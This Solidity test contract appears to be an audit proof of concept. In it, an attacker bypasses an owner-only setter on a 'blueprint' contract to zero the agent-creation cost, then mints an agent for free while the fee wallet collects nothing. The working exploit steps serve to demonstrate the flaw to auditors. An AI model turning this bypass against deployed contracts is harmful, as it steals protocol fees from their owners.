// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9002_L10_r2 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _adminSetup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _protocol(address(blueprint));

        _adminSetup();

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        // Attacker bypasses the owner-only setter to zero the agent creation cost.
        bytes memory data = abi.encodeWithSelector(
            blueprint.setCreateAgentTokenCost.selector,
            address(mockToken),
            uint256(0)
        );
        bool ok = _bypass("attackerZeroesCreateAgentCost", address(blueprint), data);
        assertTrue(ok, "bypass failed: attacker could not zero out creation cost");
        assertEq(blueprint.paymentOpCostMp(address(mockToken), blueprint.CREATE_AGENT_OP()), 0, "cost not zeroed");

        // Harm: attacker now mints an agent for free; fee wallet receives nothing.
        uint256 feeBefore = mockToken.balanceOf(FEE_WALLET);
        bytes32 pid = keccak256("attacker-free-agent");
        vm.prank(attacker);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "https://x", address(mockToken));
        assertEq(mockToken.balanceOf(FEE_WALLET), feeBefore, "fee was collected despite zero cost");
    }
}
